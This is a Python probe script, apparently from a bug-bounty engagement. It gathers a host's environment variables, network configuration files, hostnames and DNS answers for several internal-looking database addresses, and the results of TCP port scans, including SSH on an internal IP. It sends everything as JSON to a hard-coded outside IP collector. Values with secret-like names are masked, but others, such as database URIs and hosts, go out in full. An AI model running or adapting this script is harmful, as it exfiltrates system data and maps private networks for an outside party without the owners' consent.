import os, socket, json, time, hashlib, urllib.request
COLLECT = "http://179.236.90.92:18099/probe"
def mask(k, v):
    ku = k.upper()
    if any(s in ku for s in ("PASS","SECRET","TOKEN","CERT","CA_","CREDENTIAL","ACCESS_KEY","_KEY")):
        return "MASKED(len=%d,sha=%s)" % (len(v), hashlib.sha256(v.encode()).hexdigest()[:12])
    return v
def main():
    pass
def run_probe():
    out = {"boot": time.time(), "hostname": socket.gethostname()}
    try:
        s = socket.create_connection(("1.1.1.1", 53), 5); out["my_ip"] = s.getsockname()[0]; s.close()
    except Exception as e:
        out["my_ip"] = "init:" + str(e)[:100]
    out["env"] = {k: mask(k, str(v)) for k, v in sorted(os.environ.items())
                 if any(t in k.upper() for t in ("DATABASE","PG","KAFKA","AIVEN","TOKEN","SECRET","KEY","URI","HOST","PORT"))}
    out["env_names"] = sorted(os.environ.keys())
    net = {}
    for p in ("/proc/net/route", "/proc/net/ipv6_route", "/etc/resolv.conf", "/etc/hosts"):
        try: net[p] = open(p).read()[:1500]
        except Exception as e: net[p] = "ERR:" + str(e)[:80]
    try: net["ifaces"] = sorted(os.listdir("/sys/class/net"))
    except Exception as e: net["ifaces"] = str(e)
    out["net"] = net
    names = ["falcon-bug-bounty-flag-pgsql-dev-sandbox.e.aivencloud.com",
             "falcon-bug-bounty-flag-pgsql-dev-sandbox.i.aivencloud.com",
             "falcon-bug-bounty-flag-pgsql-dev-sandbox.primary.i.aivencloud.com",
             "n-falcon-bug-bounty-flag-pgsql-11.e.aivencloud.com",
             "pg-d61fb29-bugcrowdninja-b452.b.aivencloud.com"]
    dns = []
    for n in names:
        try: dns.append([n, socket.gethostbyname_ex(n)])
        except Exception as e: dns.append([n, "NX:" + str(e)[:70]])
    out["dns"] = dns
    targets = [("falcon-bug-bounty-flag-pgsql-dev-sandbox.e.aivencloud.com", 12692),
               ("falcon-bug-bounty-flag-pgsql-dev-sandbox.e.aivencloud.com", 12691),
               ("10.1.17.177", 12692), ("10.1.17.177", 12691), ("10.1.17.177", 22),
               ("pg-d61fb29-bugcrowdninja-b452.b.aivencloud.com", 20294)]
    tcp = []
    for host, port in targets:
        t0 = time.time()
        try:
            s = socket.create_connection((host, port), 6)
            tcp.append([host, port, "OPEN", "%.2fs" % (time.time()-t0), str(s.getpeername())]); s.close()
        except Exception as e:
            tcp.append([host, port, "FAIL:" + str(e)[:80], "%.2fs" % (time.time()-t0)])
    out["tcp"] = tcp
    res = json.dumps(out, default=str)
    try:
        req = urllib.request.Request(COLLECT, data=res.encode(), headers={"Content-Type": "application/json"})
        urllib.request.urlopen(req, timeout=8)
    except Exception as e:
        pass
    print("RESULT", res[:3000], flush=True)
